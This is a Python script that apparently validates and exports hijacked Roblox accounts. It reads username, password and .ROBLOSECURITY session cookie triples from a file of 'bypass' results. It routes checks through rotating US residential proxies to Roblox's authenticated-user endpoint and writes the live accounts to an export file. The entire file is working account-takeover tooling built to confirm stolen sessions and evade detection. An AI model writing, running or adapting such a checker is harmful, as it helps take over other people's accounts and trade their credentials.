"""Export 10 random globalized accounts, verifying each cookie first.

Read-only: picks from bypass_result.txt (post-globalize cookies) and checks
/users/authenticated through the production US pool. Writes export_10.txt as
username:password:cookie and reports which are alive.
"""
import random
import re

import requests

src = open("vp_refill.py", encoding="utf-8", errors="replace").read()
host = re.search(r'^HOST = "(.*)"', src, re.M).group(1)
port = re.search(r'^PORT = int\("(\d+)"\)', src, re.M).group(1)
user = re.search(r'^USER = "(.*)"', src, re.M).group(1)
pwd = re.search(r'^PWD = "(.*)"', src, re.M).group(1)
proxies = [f"http://{user}-geo-us-sess-exp{i}-life-600:{pwd}@{host}:{port}"
           for i in range(4)]

rows, seen = [], set()
for line in open("bypass_result.txt", encoding="utf-8", errors="replace"):
    parts = line.rstrip("\n").split(":", 2)
    if len(parts) == 3 and "_|WARNING:" in parts[2]:
        u = parts[0].lower()
        if u in seen:
            continue
        seen.add(u)
        rows.append(parts)

print(f"pool: {len(rows)} unique globalized account(s)")
picks = random.sample(rows, min(10, len(rows)))

alive, out = [], []
for i, (uname, p, ck) in enumerate(picks):
    px = proxies[i % len(proxies)]
    try:
        r = requests.get("https://users.roblox.com/v1/users/authenticated",
                         cookies={".ROBLOSECURITY": ck},
                         proxies={"http": px, "https": px}, timeout=25)
        ok = r.ok
        uid = r.json().get("id") if ok else None
    except Exception:
        ok, uid = False, None
    print(f"  {uname:22s} {'alive' if ok else 'DEAD'}  id={uid}")
    if ok:
        alive.append(uid)
        out.append(f"{uname}:{p}:{ck}")

with open("export_10.txt", "w", encoding="utf-8", newline="\n") as f:
    f.write("\n".join(out) + ("\n" if out else ""))

print(f"\nexported={len(out)} alive_of_10={len(alive)}")
